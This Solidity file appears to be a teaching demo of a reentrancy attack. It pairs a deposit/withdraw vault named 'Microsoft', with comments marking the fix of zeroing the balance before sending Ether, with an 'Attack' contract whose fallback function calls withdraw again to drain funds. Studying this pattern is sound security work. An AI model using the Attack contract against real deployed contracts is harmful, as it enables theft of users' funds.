// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Microsoft{


        mapping(address => uint) public balances;

        function deposit() public payable {

                balances[msg.sender] += msg.value;
        }


        function withdraw() public   {

                uint bal = balances[msg.sender];
                require(bal > 0);
                balances[msg.sender] = 0;//add here  to prevent reentrancy attack

                (bool sent, ) = msg.sender.call{value: bal}("");
                require(sent, "Failed to send Ether");
                //balances[msg.sender] = 0; //remove to prevent reentrancy attack

        }

         function getBalance() public view returns(uint){
        return address(this).balance;
    }


}


contract Attack {
    Microsoft public exploit;

    constructor(address _exploitAddress) {
        exploit = Microsoft(_exploitAddress);
    }
     fallback() external payable {
        if (address(exploit).balance >= 1 ether) {
            exploit.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether);
        exploit.deposit{value: 1 ether}();
        exploit.withdraw();
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}